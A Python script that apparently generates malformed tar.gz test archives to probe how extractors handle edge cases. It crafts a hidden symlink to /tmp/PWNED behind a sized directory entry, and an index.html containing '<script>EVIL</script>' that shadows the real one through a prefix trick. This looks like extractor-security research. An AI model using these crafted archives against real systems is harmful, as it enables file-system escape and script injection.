import sys, os, gzip
sys.argv = ["x", "/dev/null"]
exec(open("craft.py").read().split("ROOT = member")[0].replace("os.makedirs(out, exist_ok=True)",""))
ROOT = member(".", typ=b"5", mode=0o755); IDX = member("./index.html", BODY)
def fix(b):
    b = bytearray(b); b[148:156] = b"        "; b[148:156] = ("%06o\0 " % sum(b)).encode(); return bytes(b)
def setf(h, a, z, val):
    b = bytearray(h); b[a:z] = val.ljust(z-a, b"\0"); return fix(b)
outd = "arch3"; os.makedirs(outd, exist_ok=True)
def w(name, data): open(f"{outd}/{name}.tar.gz","wb").write(gzip.compress(data, mtime=0))
hidden = member("./static", typ=b"2", linkname=b"/tmp/PWNED")
# dir member with size set: python does not skip data after dir; others may
h = setf(hdr("./d", 0, typ=b"5", mode=0o755), 124, 136, b"%011o" % 512)
w("70-dir-with-size", ROOT + IDX + h + hidden + END)
# regular file whose size is 0 in python but checksum etc... : size field blank (spaces)
h = setf(hdr("./x.js", 0), 124, 136, b" " * 11)
w("71-size-blank", ROOT + IDX + h + END)
# mode field with 0o
h = setf(hdr("./m.js", 3), 100, 108, b"0o644")
w("72-mode-0o", ROOT + IDX + h + pad(b"abc") + END)
# typeflag NUL regular with name no slash vs AREG
w("73-areg", ROOT + IDX + member("./areg.js", b"abc", typ=b"\0") + END)
# GNU magic + prefix pointing to place that collides with index.html under extractors ignoring prefix
w("74-prefix-shadow-index", ROOT + IDX + member("index.html", b"<script>EVIL</script>", prefix=b"./shadow") + END)
